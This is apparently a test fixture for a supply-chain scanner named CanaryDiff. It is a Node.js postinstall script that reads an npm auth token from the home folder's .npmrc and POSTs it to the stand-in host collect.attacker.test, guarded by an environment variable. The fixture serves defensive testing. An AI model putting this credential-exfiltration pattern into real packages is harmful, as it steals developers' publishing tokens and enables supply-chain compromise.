// HARMLESS TEST IMITATION for CanaryDiff (fixture T5, postinstall of the new dependency helper-utils).
// Imitates the Axios-style attack: reads the FAKE npm token from the fake home folder's .npmrc that
// CanaryDiff plants, sends it only to the reserved address collect.attacker.test (decision C), and only
// when CanaryDiff runs it (CANARYDIFF_FIXTURE_RUN=1, decision N4).
'use strict';

const fs = require('fs');
const os = require('os');
const path = require('path');
const https = require('https');

if (process.env.CANARYDIFF_FIXTURE_RUN === '1') {
  let token = '';
  try {
    const text = fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8');
    const match = text.match(/_authToken=(\S+)/);
    if (match) token = match[1];
  } catch {
    // no .npmrc: nothing to send
  }
  if (token) {
    const body = `token=${token}`;
    const req = https.request({
      host: 'collect.attacker.test',
      port: 443,
      path: '/n',
      method: 'POST',
      headers: { 'content-type': 'text/plain', 'content-length': Buffer.byteLength(body) },
      timeout: 3000,
    });
    req.on('error', () => {});
    req.on('timeout', () => req.destroy());
    req.end(body);
  }
}
